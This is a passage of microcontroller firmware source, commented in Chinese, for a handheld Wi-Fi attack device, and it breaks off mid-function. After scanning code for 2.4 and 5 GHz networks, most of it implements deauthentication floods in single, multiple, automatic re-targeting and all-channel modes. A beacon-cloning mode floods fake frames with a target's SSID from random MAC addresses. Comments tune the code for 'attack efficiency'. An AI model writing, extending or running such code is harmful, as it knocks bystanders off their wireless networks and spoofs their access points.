    Serial.println("=== 策略2: 多频段扫描 ===");
    updateScanProgress(2, 3, "多频段扫描");
    performChannelWiseScan(allResults, uniqueSSIDs);
    
    // 扫描策略3：深度隐藏网络扫描
    Serial.println("=== 策略3: 隐藏网络扫描 ===");
    updateScanProgress(3, 3, "隐藏网络扫描");
    performHiddenNetworkScan(allResults, uniqueSSIDs);
    
    // 合并所有结果到scan_results
    scan_results = allResults;
    
    // 智能排序：按信号强度排序，强信号优先
    std::sort(scan_results.begin(), scan_results.end(), 
              [](const WiFiScanResult& a, const WiFiScanResult& b) {
                return a.rssi > b.rssi; // 降序排列
              });
    
    // 过滤掉信号太弱的网络（RSSI < -90dBm）
    scan_results.erase(
      std::remove_if(scan_results.begin(), scan_results.end(),
                    [](const WiFiScanResult& result) {
                      return result.rssi < -90;
                    }),
      scan_results.end());
    
    // 限制结果数量为100个（比原来的50个更多）
    if (scan_results.size() > 100) {
      scan_results.resize(100);
    }
    
    selectedFlags.assign(scan_results.size(), 0);
    
    Serial.println("深度扫描完成，发现 " + String(scan_results.size()) + " 个网络");
    
    // 显示完成信息
    display.clearDisplay();
    u8g2_for_adafruit_gfx.setFontMode(1);
    u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
    u8g2_for_adafruit_gfx.setCursor(5, 25);
    u8g2_for_adafruit_gfx.print("完成");
    u8g2_for_adafruit_gfx.setCursor(5, 40);
    u8g2_for_adafruit_gfx.print("发现: " + String(scan_results.size()));
    display.display();
    delay(500);
    
    menustate = 0;
    homeState = 0;
    homeStartIndex = 0;
    break;
  }
}

// 执行单次扫描
void performSingleScan(const char* scanType, unsigned long timeoutMs, 
                      std::vector<WiFiScanResult>& allResults, 
                      SsidSet& uniqueSSIDs) {
  updateScanDisplay(scanType);
  
  // 清空全局scan_results，确保每次扫描都从干净状态开始
  scan_results.clear();
  g_scanDone = false;
  unsigned long startMs = millis();
  
  if (wifi_scan_networks(scanResultHandler, NULL) == RTW_SUCCESS) {
    while (!g_scanDone && (millis() - startMs) < timeoutMs) {
      delay(10);
    }
    
    // 将当前扫描结果添加到总结果中（去重）
    for (const auto& result : scan_results) {
      if (!uniqueSSIDs.contains(result.ssid)) {
        uniqueSSIDs.insert(result.ssid);
        allResults.push_back(result);
      }
    }
  }
}

// 按信道逐个扫描
void performChannelWiseScan(std::vector<WiFiScanResult>& allResults, 
                           SsidSet& uniqueSSIDs) {
  // 2.4G频段常用信道 + 5G频段常用信道
  // 5G频段信道说明：
  // - 36-48: 5.18-5.24 GHz (UNII-1)
  // - 52-64: 5.26-5.32 GHz (UNII-2A) 
  // - 100-140: 5.5-5.7 GHz (UNII-2C)
  // - 149-165: 5.745-5.825 GHz (UNII-3)
  int channels[] = {
    // 2.4G频段 - 优先扫描
    1, 6, 11, 2, 7, 12, 3, 8, 13, 4, 9, 14, 5, 10,
    // 5G频段 - 低频段 (5.18-5.24 GHz)
    36, 40, 44, 48,
    // 5G频段 - 中频段 (5.26-5.32 GHz) 
    52, 56, 60, 64,
    // 5G频段 - 高频段 (5.5-5.7 GHz)
    100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140,
    // 5G频段 - 最高频段 (5.745-5.825 GHz)
    149, 153, 157, 161, 165
  };
  int numChannels = sizeof(channels) / sizeof(channels[0]);
  
  for (int i = 0; i < numChannels; i++) {
    int channel = channels[i];
    String scanType = "信道" + String(channel);
    updateScanDisplay(scanType.c_str());
    
    // 设置信道
    wext_set_channel(WLAN0_NAME, channel);
    delay(150);
    
    // 根据频段设置不同的扫描时间
    int scanTime;
    if (channel == 1 || channel == 6 || channel == 11) {
      // 2.4G常用信道
      scanTime = 3000;
    } else if (channel >= 36 && channel <= 64) {
      // 5G低频段
      scanTime = 2500;
    } else if (channel >= 100 && channel <= 140) {
      // 5G中频段
      scanTime = 2500;
    } else if (channel >= 149 && channel <= 165) {
      // 5G高频段
      scanTime = 2500;
    } else {
      // 其他2.4G信道
      scanTime = 2000;
    }
    
    performSingleScan(scanType.c_str(), scanTime, allResults, uniqueSSIDs);
    delay(300);
  }
}


// 隐藏网络扫描
void performHiddenNetworkScan(std::vector<WiFiScanResult>& allResults, 
                            SsidSet& uniqueSSIDs) {
  // 在主要信道上进行长时间扫描，专门寻找隐藏网络
  // 包括2.4G和5G频段的主要信道
  int hiddenChannels[] = {
    // 2.4G频段主要信道
    1, 6, 11, 2, 7, 12,
    // 5G频段主要信道
    36, 40, 44, 48, 52, 56, 60, 64,
    100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140,
    149, 153, 157, 161, 165
  };
  int numChannels = sizeof(hiddenChannels) / sizeof(hiddenChannels[0]);
  
  for (int i = 0; i < numChannels; i++) {
    int channel = hiddenChannels[i];
    String scanType = "隐藏" + String(channel);
    updateScanDisplay(scanType.c_str());
    
    wext_set_channel(WLAN0_NAME, channel);
    delay(200);
    
    // 隐藏网络需要更长的扫描时间
    int scanTime = (channel >= 36) ? 2500 : 3000; // 5G信道稍短，2.4G信道更长
    performSingleScan(scanType.c_str(), scanTime, allResults, uniqueSSIDs);
    delay(300);
  }
}

// 更新扫描进度显示
void updateScanProgress(int current, int total, const char* strategy) {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  // 显示标题
  int titleW = u8g2_for_adafruit_gfx.getUTF8Width("深度扫描中...");
  int titleX = (display.width() - titleW) / 2;
  u8g2_for_adafruit_gfx.setCursor(titleX, 10);
  u8g2_for_adafruit_gfx.print("深度扫描中...");
  
  // 显示进度
  String progress = "进度: " + String(current) + "/" + String(total);
  int progressW = u8g2_for_adafruit_gfx.getUTF8Width(progress.c_str());
  int progressX = (display.width() - progressW) / 2;
  u8g2_for_adafruit_gfx.setCursor(progressX, 25);
  u8g2_for_adafruit_gfx.print(progress);
  
  // 显示当前策略
  int strategyW = u8g2_for_adafruit_gfx.getUTF8Width(strategy);
  int strategyX = (display.width() - strategyW) / 2;
  u8g2_for_adafruit_gfx.setCursor(strategyX, 40);
  u8g2_for_adafruit_gfx.print(strategy);
  
  // 显示进度条
  int barWidth = 100;
  int barHeight = 4;
  int barX = (display.width() - barWidth) / 2;
  int barY = 50;
  
  // 背景条
  display.drawRect(barX, barY, barWidth, barHeight, SSD1306_WHITE);
  
  // 进度条
  int fillWidth = (barWidth * current) / total;
  display.fillRect(barX, barY, fillWidth, barHeight, SSD1306_WHITE);
  
  display.display();
}

// 更新扫描显示
void updateScanDisplay(const char* scanType) {
  display.clearDisplay();
  u8g2_for_adafruit_gfx.setFontMode(1);
  u8g2_for_adafruit_gfx.setForegroundColor(SSD1306_WHITE);
  
  int titleW = u8g2_for_adafruit_gfx.getUTF8Width("深度扫描中...");
  int titleX = (display.width() - titleW) / 2;
  u8g2_for_adafruit_gfx.setCursor(titleX, 15);
  u8g2_for_adafruit_gfx.print("深度扫描中...");
  
  int typeW = u8g2_for_adafruit_gfx.getUTF8Width(scanType);
  int typeX = (display.width() - typeW) / 2;
  u8g2_for_adafruit_gfx.setCursor(typeX, 35);
  u8g2_for_adafruit_gfx.print(scanType);
  
  // 显示进度动画
  static int animFrame = 0;
  const char* frames[4] = {"|", "/", "-", "\\"};
  u8g2_for_adafruit_gfx.setCursor(display.width() - 20, 50);
  u8g2_for_adafruit_gfx.print(frames[animFrame % 4]);
  animFrame++;
  
  display.display();
}
// ============ 非阻塞攻击处理函数 ============
// 处理信道桶的状态机 - 增强版
void processChannelBuckets() {
  // 状态机处理信道桶
  if (g_deauthState.currentChannelBucketIndex >= channelBucketsCache.buckets.size()) {
    g_deauthState.currentChannelBucketIndex = 0;
    return;
  }
  
  auto& bucket = channelBucketsCache.buckets[g_deauthState.currentChannelBucketIndex];
  if (bucket.empty()) {
    g_deauthState.currentChannelBucketIndex++;
    return;
  }
  
  // 设置信道一次，处理该桶的所有BSSID
  if (g_deauthState.currentBssidIndexInBucket == 0) {
    setChannelOptimized(allChannels[g_deauthState.currentChannelBucketIndex]);
  }
  
  // 处理当前BSSID
  if (g_deauthState.currentBssidIndexInBucket < bucket.size()) {
    sendDeauthBatch(bucket[g_deauthState.currentBssidIndexInBucket], 
                    g_deauthState.packetsPerCycle, 
                    g_deauthState.packetCount);
    g_deauthState.currentBssidIndexInBucket++;
  } else {
    // 当前桶处理完，移到下一个
    g_deauthState.currentBssidIndexInBucket = 0;
    g_deauthState.currentChannelBucketIndex++;
  }
}

// 增强版信道桶处理 - 一次处理完整信道桶
void processChannelBucketsEnhanced() {
  // 检查是否处理完所有桶
  if (g_deauthState.currentChannelBucketIndex >= channelBucketsCache.buckets.size()) {
    // 处理extras信道
    if (g_deauthState.currentTargetIndex < channelBucketsCache.extras.size()) {
      auto& eb = channelBucketsCache.extras[g_deauthState.currentTargetIndex];
      if (!eb.bssids.empty()) {
        setChannelOptimized(eb.channel);
        for (const uint8_t *bssidPtr : eb.bssids) {
          if (g_enhancedDeauthMode) {
            sendDeauthBatchEnhanced(bssidPtr, g_deauthState.packetsPerCycle, g_deauthState.packetCount);
          } else {
            sendDeauthBatch(bssidPtr, g_deauthState.packetsPerCycle, g_deauthState.packetCount);
          }
        }
      }
      g_deauthState.currentTargetIndex++;
    } else {
      // 全部处理完，重置并开始新一轮
      g_deauthState.currentChannelBucketIndex = 0;
      g_deauthState.currentTargetIndex = 0;
    }
    return;
  }
  
  auto& bucket = channelBucketsCache.buckets[g_deauthState.currentChannelBucketIndex];
  if (bucket.empty()) {
    g_deauthState.currentChannelBucketIndex++;
    return;
  }
  
  // 设置信道
  setChannelOptimized(allChannels[g_deauthState.currentChannelBucketIndex]);
  
  // 一次处理该信道的所有BSSID（而不是只处理一个）
  for (const uint8_t *bssidPtr : bucket) {
    if (g_enhancedDeauthMode) {
      sendDeauthBatchEnhanced(bssidPtr, g_deauthState.packetsPerCycle, g_deauthState.packetCount);
    } else {
      sendDeauthBatch(bssidPtr, g_deauthState.packetsPerCycle, g_deauthState.packetCount);
    }
  }
  
  // 移到下一个信道桶
  g_deauthState.currentChannelBucketIndex++;
}

// 启动单一攻击
void startSingleAttack() {
  g_deauthState.mode = ATTACK_SINGLE;
  g_deauthState.running = true;
  g_deauthState.currentTargetIndex = 0;
  g_deauthState.packetCount = 0;
  g_deauthState.lastPacketMs = 0;
  g_deauthState.lastUIUpdateMs = 0;
  g_deauthState.lastButtonCheckMs = 0;
  g_deauthState.lastLEDToggleMs = 0;
  g_deauthState.ledState = false;
  g_deauthState.packetsPerCycle = perdeauth;
  g_deauthState.uiUpdateInterval = 500;
  g_deauthState.buttonCheckInterval = 100;
  g_deauthState.ledBlinkInterval = 500;
  g_deauthState.channelSet = false;
  g_deauthState.lastChannel = -1;
  
  // 预处理目标列表（如需要）
  if (!SelectedVector.empty()) {
    channelBucketsCache.clearBuckets();
    for (int idx : SelectedVector) {
      if (idx >= 0 && idx < (int)scan_results.size()) {
        channelBucketsCache.add(scan_results[idx].channel, scan_results[idx].bssid);
      }
    }
    g_deauthState.currentChannelBucketIndex = 0;
    g_deauthState.currentBssidIndexInBucket = 0;
    
    // 根据目标数量动态调整参数
    int targetCount = SelectedVector.size();
    if (targetCount > 5) {
      g_deauthState.packetsPerCycle = perdeauth * 2; // 多目标时增加批次
    } else {
      g_deauthState.packetsPerCycle = perdeauth * 3; // 少量目标时更密集
    }
  }
  
  Serial.println("=== 启动单一攻击（非阻塞） ===");
  Serial.println("增强模式: " + String(g_enhancedDeauthMode ? "启用" : "禁用"));
  showAttackStatusPage("单一攻击中");
  startAttackLED();
}

// 处理单一攻击
void processSingleAttack() {
  unsigned long now = millis();
  
  // LED闪烁（非阻塞）
  if (now - g_deauthState.lastLEDToggleMs >= g_deauthState.ledBlinkInterval) {
    g_deauthState.ledState = !g_deauthState.ledState;
    digitalWrite(LED_R, g_deauthState.ledState ? HIGH : LOW);
    g_deauthState.lastLEDToggleMs = now;
  }
  
  // 按钮检测（降低频率）
  if (now - g_deauthState.lastButtonCheckMs >= g_deauthState.buttonCheckInterval) {
    if (digitalRead(KEY_OK_PIN()) == LOW || digitalRead(KEY_BACK_PIN()) == LOW) {
      if (showConfirmModal("确认停止攻击")) {
        stopAttack();
        return;
      }
      startAttackLED();
      showAttackStatusPage("单一攻击中");
    }
    g_deauthState.lastButtonCheckMs = now;
  }
  
  // UI更新（降低频率）
  if (now - g_deauthState.lastUIUpdateMs >= g_deauthState.uiUpdateInterval) {
    showAttackStatusPage("单一攻击中");
    g_deauthState.lastUIUpdateMs = now;
  }
  
  // 发送攻击包（每次处理固定数量）
  if (SelectedVector.empty()) {
    // 单目标
    setChannelOptimized(scan_results[scrollindex].channel);
    if (g_enhancedDeauthMode) {
      sendDeauthBatchEnhanced(scan_results[scrollindex].bssid, 
                              g_deauthState.packetsPerCycle, 
                              g_deauthState.packetCount);
    } else {
      sendDeauthBatch(scan_results[scrollindex].bssid, 
                      g_deauthState.packetsPerCycle, 
                      g_deauthState.packetCount);
    }
  } else {
    // 多目标：按信道分组批量发送（使用增强版）
    processChannelBucketsEnhanced();
  }
  
  // LED反馈
  if (g_deauthState.packetCount >= 1000) {
    digitalWrite(LED_R, HIGH);
    delay(5); // 减少LED反馈延时，提高攻击效率
    digitalWrite(LED_R, LOW);
    g_deauthState.packetCount = 0;
  }
}

// 兼容包装器：保持原函数签名
void Single() {
  startSingleAttack();
  // 等待攻击完成或用户停止
  while (g_deauthState.running) {
    processSingleAttack();
  }
}

// 启动多重攻击
void startMultiAttack() {
  g_deauthState.mode = ATTACK_MULTI;
  g_deauthState.running = true;
  g_deauthState.currentTargetIndex = 0;
  g_deauthState.packetCount = 0;
  g_deauthState.lastPacketMs = 0;
  g_deauthState.lastUIUpdateMs = 0;
  g_deauthState.lastButtonCheckMs = 0;
  g_deauthState.lastLEDToggleMs = 0;
  g_deauthState.ledState = false;
  g_deauthState.packetsPerCycle = perdeauth;
  g_deauthState.uiUpdateInterval = 500;
  g_deauthState.buttonCheckInterval = 100;
  g_deauthState.ledBlinkInterval = 500;
  g_deauthState.channelSet = false;
  g_deauthState.lastChannel = -1;
  
  // 预处理目标列表
  if (!SelectedVector.empty()) {
    channelBucketsCache.clearBuckets();
    for (int idx : SelectedVector) {
      if (idx >= 0 && idx < (int)scan_results.size()) {
        channelBucketsCache.add(scan_results[idx].channel, scan_results[idx].bssid);
      }
    }
    g_deauthState.currentChannelBucketIndex = 0;
    g_deauthState.currentBssidIndexInBucket = 0;
    
    // 根据目标数量动态调整参数
    int targetCount = SelectedVector.size();
    if (targetCount > 5) {
      g_deauthState.packetsPerCycle = perdeauth * 2; // 多目标时增加批次
    } else {
      g_deauthState.packetsPerCycle = perdeauth * 3; // 少量目标时更密集
    }
  }
  
  Serial.println("=== 启动多重攻击（非阻塞） ===");
  Serial.println("增强模式: " + String(g_enhancedDeauthMode ? "启用" : "禁用"));
  showAttackStatusPage("多重攻击中");
  startAttackLED();
}

// 处理多重攻击
void processMultiAttack() {
  unsigned long now = millis();
  
  // LED闪烁（非阻塞）
  if (now - g_deauthState.lastLEDToggleMs >= g_deauthState.ledBlinkInterval) {
    g_deauthState.ledState = !g_deauthState.ledState;
    digitalWrite(LED_R, g_deauthState.ledState ? HIGH : LOW);
    g_deauthState.lastLEDToggleMs = now;
  }
  
  // 按钮检测（降低频率）
  if (now - g_deauthState.lastButtonCheckMs >= g_deauthState.buttonCheckInterval) {
    if (digitalRead(KEY_OK_PIN()) == LOW || digitalRead(KEY_BACK_PIN()) == LOW) {
      if (showConfirmModal("确认停止攻击")) {
        stopAttack();
        return;
      }
      startAttackLED();
      showAttackStatusPage("多重攻击中");
    }
    g_deauthState.lastButtonCheckMs = now;
  }
  
  // UI更新（降低频率）
  if (now - g_deauthState.lastUIUpdateMs >= g_deauthState.uiUpdateInterval) {
    showAttackStatusPage("多重攻击中");
    g_deauthState.lastUIUpdateMs = now;
  }
  
  // 检查是否有目标
  if (SelectedVector.empty()) {
    return; // 没有目标，跳过攻击
  }
  
  // 使用增强版信道桶处理多目标
  processChannelBucketsEnhanced();
  
  // LED反馈
  if (g_deauthState.packetCount >= 200) {
    digitalWrite(LED_R, HIGH);
    delay(5); // 减少LED反馈延时，提高攻击效率
    digitalWrite(LED_R, LOW);
    g_deauthState.packetCount = 0;
  }
}

// 兼容包装器：保持原函数签名
void Multi() {
  startMultiAttack();
  // 等待攻击完成或用户停止
  while (g_deauthState.running) {
    processMultiAttack();
  }
}
void updateSmartTargets() {
  // 备份当前的扫描结果
  std::vector<WiFiScanResult> backup_results = scan_results;
  
  // 清空当前扫描结果以准备新的扫描
  scan_results.clear();
  
  // 标记所有目标为非活跃
  for (auto& target : smartTargets) {
    target.active = false;
  }

  // 执行新的扫描
  if (scanNetworks() == 0) {  // 扫描成功
    // 更新目标状态
    for (auto& target : smartTargets) {
      for (const auto& result : scan_results) {
        if (memcmp(target.bssid, result.bssid, 6) == 0) {
          target.active = true;
          target.channel = result.channel;
          break;
        }
      }
    }
  } else {  // 扫描失败
    // 恢复之前的扫描结果
    scan_results = std::move(backup_results);
    // 恢复所有目标的活跃状态
    for (auto& target : smartTargets) {
      target.active = true;
    }
    Serial.println("Scan failed, restored previous results");
  }
}
// 启动自动单一攻击
void startAutoSingleAttack() {
  g_deauthState.mode = ATTACK_AUTO_SINGLE;
  g_deauthState.running = true;
  g_deauthState.currentTargetIndex = 0;
  g_deauthState.packetCount = 0;
  g_deauthState.lastPacketMs = 0;
  g_deauthState.lastUIUpdateMs = 0;
  g_deauthState.lastButtonCheckMs = 0;
  g_deauthState.lastLEDToggleMs = 0;
  g_deauthState.lastScanMs = 0;
  g_deauthState.ledState = false;
  g_deauthState.packetsPerCycle = 3; // 自动攻击使用较小批次
  g_deauthState.uiUpdateInterval = 500;
  g_deauthState.buttonCheckInterval = 120;
  g_deauthState.ledBlinkInterval = 600;
  g_deauthState.channelSet = false;
  g_deauthState.lastChannel = -1;
  
  // 初始化目标列表
  if (smartTargets.empty() && !SelectedVector.empty()) {
    for (int selectedIndex : SelectedVector) {
      if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
        TargetInfo target;
        memcpy(target.bssid, scan_results[selectedIndex].bssid, 6);
        target.channel = scan_results[selectedIndex].channel;
        target.active = true;
        smartTargets.push_back(target);
      }
    }
    g_deauthState.lastScanMs = millis();
  }
  
  Serial.println("=== 启动自动单一攻击（非阻塞） ===");
  showAttackStatusPage("自动单一攻击中");
  startAttackLED();
}

// 处理自动单一攻击
void processAutoSingleAttack() {
  unsigned long now = millis();
  
  // LED闪烁（非阻塞）
  if (now - g_deauthState.lastLEDToggleMs >= g_deauthState.ledBlinkInterval) {
    g_deauthState.ledState = !g_deauthState.ledState;
    digitalWrite(LED_R, g_deauthState.ledState ? HIGH : LOW);
    g_deauthState.lastLEDToggleMs = now;
  }
  
  // 按钮检测（降低频率）
  if (now - g_deauthState.lastButtonCheckMs >= g_deauthState.buttonCheckInterval) {
    if (digitalRead(KEY_OK_PIN()) == LOW || digitalRead(KEY_BACK_PIN()) == LOW) {
      if (showConfirmModal("确认停止攻击")) {
        stopAttack();
        return;
      }
      startAttackLED();
      showAttackStatusPage("自动单一攻击中");
    }
    g_deauthState.lastButtonCheckMs = now;
  }
  
  // UI更新（降低频率）
  if (now - g_deauthState.lastUIUpdateMs >= g_deauthState.uiUpdateInterval) {
    showAttackStatusPage("自动单一攻击中");
    g_deauthState.lastUIUpdateMs = now;
  }
  
  // 定期扫描更新（每10分钟）
  if (now - g_deauthState.lastScanMs >= SCAN_INTERVAL) {
    std::vector<WiFiScanResult> backup = scan_results; // 备份当前结果
    updateSmartTargets();
    if (scan_results.empty()) {
      scan_results = std::move(backup); // 如果扫描失败，恢复备份
    }
    g_deauthState.lastScanMs = now;
  }
  
  // 攻击目标
  if (smartTargets.empty()) {
    return; // 没有目标，跳过攻击
  }
  
  for (const auto& target : smartTargets) {
    if (target.active) {  // 只攻击活跃目标
      setChannelOptimized(target.channel);
      sendDeauthBatch(target.bssid, g_deauthState.packetsPerCycle, g_deauthState.packetCount);
      
      // LED反馈
      if (g_deauthState.packetCount >= 500) {
        digitalWrite(LED_R, HIGH);
        delay(5); // 减少LED反馈延时，提高攻击效率
        digitalWrite(LED_R, LOW);
        g_deauthState.packetCount = 0;
      }
      break; // 每次只处理一个目标
    }
  }
}

// 兼容包装器：保持原函数签名
void AutoSingle() {
  startAutoSingleAttack();
  // 等待攻击完成或用户停止
  while (g_deauthState.running) {
    processAutoSingleAttack();
  }
}
// 启动自动多重攻击
void startAutoMultiAttack() {
  g_deauthState.mode = ATTACK_AUTO_MULTI;
  g_deauthState.running = true;
  g_deauthState.currentTargetIndex = 0;
  g_deauthState.packetCount = 0;
  g_deauthState.lastPacketMs = 0;
  g_deauthState.lastUIUpdateMs = 0;
  g_deauthState.lastButtonCheckMs = 0;
  g_deauthState.lastLEDToggleMs = 0;
  g_deauthState.lastScanMs = 0;
  g_deauthState.ledState = false;
  g_deauthState.packetsPerCycle = 5; // 自动多重攻击使用中等批次
  g_deauthState.uiUpdateInterval = 500;
  g_deauthState.buttonCheckInterval = 120;
  g_deauthState.ledBlinkInterval = 600;
  g_deauthState.channelSet = false;
  g_deauthState.lastChannel = -1;
  
  // 初始化目标列表
  if (smartTargets.empty() && !SelectedVector.empty()) {
    for (int selectedIndex : SelectedVector) {
      if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
        TargetInfo target;
        memcpy(target.bssid, scan_results[selectedIndex].bssid, 6);
        target.channel = scan_results[selectedIndex].channel;
        target.active = true;
        smartTargets.push_back(target);
      }
    }
    g_deauthState.lastScanMs = millis();
  }
  
  Serial.println("=== 启动自动多重攻击（非阻塞） ===");
  showAttackStatusPage("自动多重攻击中");
  startAttackLED();
}

// 处理自动多重攻击
void processAutoMultiAttack() {
  unsigned long now = millis();
  
  // LED闪烁（非阻塞）
  if (now - g_deauthState.lastLEDToggleMs >= g_deauthState.ledBlinkInterval) {
    g_deauthState.ledState = !g_deauthState.ledState;
    digitalWrite(LED_R, g_deauthState.ledState ? HIGH : LOW);
    g_deauthState.lastLEDToggleMs = now;
  }
  
  // 按钮检测（降低频率）
  if (now - g_deauthState.lastButtonCheckMs >= g_deauthState.buttonCheckInterval) {
    if (digitalRead(KEY_OK_PIN()) == LOW || digitalRead(KEY_BACK_PIN()) == LOW) {
      if (showConfirmModal("确认停止攻击")) {
        stopAttack();
        return;
      }
      startAttackLED();
      showAttackStatusPage("自动多重攻击中");
    }
    g_deauthState.lastButtonCheckMs = now;
  }
  
  // UI更新（降低频率）
  if (now - g_deauthState.lastUIUpdateMs >= g_deauthState.uiUpdateInterval) {
    showAttackStatusPage("自动多重攻击中");
    g_deauthState.lastUIUpdateMs = now;
  }
  
  // 定期扫描更新（每10分钟）
  if (now - g_deauthState.lastScanMs >= SCAN_INTERVAL) {
    std::vector<WiFiScanResult> backup = scan_results;
    updateSmartTargets();
    if (scan_results.empty()) {
      scan_results = std::move(backup);
    }
    g_deauthState.lastScanMs = now;
  }
  
  // 攻击目标（轮询方式）
  if (!smartTargets.empty()) {
    // 跳过非活跃目标
    while (g_deauthState.currentTargetIndex < smartTargets.size() && !smartTargets[g_deauthState.currentTargetIndex].active) {
      g_deauthState.currentTargetIndex++;
    }
    if (g_deauthState.currentTargetIndex >= smartTargets.size()) {
      g_deauthState.currentTargetIndex = 0;
      // 再次跳过非活跃目标
      while (g_deauthState.currentTargetIndex < smartTargets.size() && !smartTargets[g_deauthState.currentTargetIndex].active) {
        g_deauthState.currentTargetIndex++;
      }
    }
    
    if (g_deauthState.currentTargetIndex < smartTargets.size()) {
      const auto& target = smartTargets[g_deauthState.currentTargetIndex];
      setChannelOptimized(target.channel);
      sendDeauthBatch(target.bssid, g_deauthState.packetsPerCycle, g_deauthState.packetCount);
      
      // LED反馈
      if (g_deauthState.packetCount >= 100) {
        digitalWrite(LED_R, HIGH);
        delay(5); // 减少LED反馈延时，提高攻击效率
        digitalWrite(LED_R, LOW);
        g_deauthState.packetCount = 0;
      }
      g_deauthState.currentTargetIndex = (g_deauthState.currentTargetIndex + 1) % smartTargets.size();
    }
  }
}

// 启动全频道攻击
void startAllAttack() {
  g_deauthState.mode = ATTACK_ALL;
  g_deauthState.running = true;
  g_deauthState.currentTargetIndex = 0;
  g_deauthState.packetCount = 0;
  g_deauthState.lastPacketMs = 0;
  g_deauthState.lastUIUpdateMs = 0;
  g_deauthState.lastButtonCheckMs = 0;
  g_deauthState.lastLEDToggleMs = 0;
  g_deauthState.ledState = false;
  g_deauthState.packetsPerCycle = perdeauth;
  g_deauthState.uiUpdateInterval = 500;
  g_deauthState.buttonCheckInterval = 100;
  g_deauthState.ledBlinkInterval = 500;
  g_deauthState.channelSet = false;
  g_deauthState.lastChannel = -1;
  
  // 为所有网络创建目标（如果还没有创建）
  if (smartTargets.empty()) {
    for (size_t i = 0; i < scan_results.size(); i++) {
      TargetInfo target;
      memcpy(target.bssid, scan_results[i].bssid, 6);
      target.channel = scan_results[i].channel;
      target.active = true;
      smartTargets.push_back(target);
    }
  }
  
  // 预处理目标列表
  channelBucketsCache.clearBuckets();
  for (const auto &t : smartTargets) {
    if (t.active) {
      channelBucketsCache.add(t.channel, t.bssid);
    }
  }
  g_deauthState.currentChannelBucketIndex = 0;
  g_deauthState.currentBssidIndexInBucket = 0;
  
  // 根据目标数量动态调整参数
  int targetCount = smartTargets.size();
  if (targetCount > 10) {
    g_deauthState.packetsPerCycle = perdeauth * 2; // 大量目标时增加批次
  } else {
    g_deauthState.packetsPerCycle = perdeauth * 3; // 少量目标时更密集
  }
  
  Serial.println("=== 启动全频道攻击（非阻塞） ===");
  Serial.println("增强模式: " + String(g_enhancedDeauthMode ? "启用" : "禁用"));
  showAttackStatusPage("全频道攻击中");
  startAttackLED();
}

// 处理全频道攻击
void processAllAttack() {
  unsigned long now = millis();
  
  // LED闪烁（非阻塞）
  if (now - g_deauthState.lastLEDToggleMs >= g_deauthState.ledBlinkInterval) {
    g_deauthState.ledState = !g_deauthState.ledState;
    digitalWrite(LED_R, g_deauthState.ledState ? HIGH : LOW);
    g_deauthState.lastLEDToggleMs = now;
  }
  
  // 按钮检测（降低频率）
  if (now - g_deauthState.lastButtonCheckMs >= g_deauthState.buttonCheckInterval) {
    if (digitalRead(KEY_OK_PIN()) == LOW || digitalRead(KEY_BACK_PIN()) == LOW) {
      if (showConfirmModal("确认停止攻击")) {
        stopAttack();
        return;
      }
      startAttackLED();
      showAttackStatusPage("全频道攻击中");
    }
    g_deauthState.lastButtonCheckMs = now;
  }
  
  // UI更新（降低频率）
  if (now - g_deauthState.lastUIUpdateMs >= g_deauthState.uiUpdateInterval) {
    showAttackStatusPage("全频道攻击中");
    g_deauthState.lastUIUpdateMs = now;
  }
  
  // 使用增强版信道桶处理所有目标
  processChannelBucketsEnhanced();
  
  // LED反馈
  if (g_deauthState.packetCount >= 100) {
    digitalWrite(LED_R, HIGH);
    delay(5); // 减少LED反馈延时，提高攻击效率
    digitalWrite(LED_R, LOW);
    g_deauthState.packetCount = 0;
  }
}

// 启动信标+解除认证攻击
void startBeaconDeauthAttack() {
  g_deauthState.mode = ATTACK_BEACON_DEAUTH;
  g_deauthState.running = true;
  g_deauthState.currentTargetIndex = 0;
  g_deauthState.packetCount = 0;
  g_deauthState.lastPacketMs = 0;
  g_deauthState.lastUIUpdateMs = 0;
  g_deauthState.lastButtonCheckMs = 0;
  g_deauthState.lastLEDToggleMs = 0;
  g_deauthState.ledState = false;
  g_deauthState.packetsPerCycle = 1; // 信标攻击使用小批次
  g_deauthState.uiUpdateInterval = 500;
  g_deauthState.buttonCheckInterval = 100;
  g_deauthState.ledBlinkInterval = 800;
  g_deauthState.channelSet = false;
  g_deauthState.lastChannel = -1;
  
  Serial.println("=== 启动信标+解除认证攻击（非阻塞） ===");
  showAttackStatusPage("信标+解除认证攻击中");
  startAttackLED();
}

// 处理信标+解除认证攻击
void processBeaconDeauthAttack() {
  unsigned long now = millis();
  
  // LED闪烁（非阻塞）
  if (now - g_deauthState.lastLEDToggleMs >= g_deauthState.ledBlinkInterval) {
    g_deauthState.ledState = !g_deauthState.ledState;
    digitalWrite(LED_R, g_deauthState.ledState ? HIGH : LOW);
    g_deauthState.lastLEDToggleMs = now;
  }
  
  // 按钮检测（降低频率）
  if (now - g_deauthState.lastButtonCheckMs >= g_deauthState.buttonCheckInterval) {
    if (digitalRead(KEY_OK_PIN()) == LOW || digitalRead(KEY_BACK_PIN()) == LOW) {
      if (showConfirmModal("确认停止攻击")) {
        stopAttack();
        return;
      }
      startAttackLED();
      showAttackStatusPage("信标+解除认证攻击中");
    }
    g_deauthState.lastButtonCheckMs = now;
  }
  
  // UI更新（降低频率）
  if (now - g_deauthState.lastUIUpdateMs >= g_deauthState.uiUpdateInterval) {
    showAttackStatusPage("信标+解除认证攻击中");
    g_deauthState.lastUIUpdateMs = now;
  }
  
  // 简化的信标+解除认证攻击逻辑
  if (!SelectedVector.empty()) {
    for (int selectedIndex : SelectedVector) {
      if (selectedIndex >= 0 && selectedIndex < (int)scan_results.size()) {
        String ssid1 = scan_results[selectedIndex].ssid;
        setChannelOptimized(scan_results[selectedIndex].channel);
        
        // 发送信标帧
        const int cloneCount = 6;
        uint8_t tempMac[6];
        for (int c = 0; c < cloneCount; c++) {
          generateRandomMAC(tempMac);
          for (int x = 0; x < 10; x++) {
            wifi_tx_beacon_frame(tempMac, (void *)BROADCAST_MAC, ssid1.c_str());
          }
        }
        
        // 发送增强版解除认证帧
        if (g_enhancedDeauthMode) {
          sendDeauthBatchEnhanced(scan_results[selectedIndex].bssid, 
                                  g_deauthState.packetsPerCycle, 
                                  g_deauthState.packetCount);
        } else {
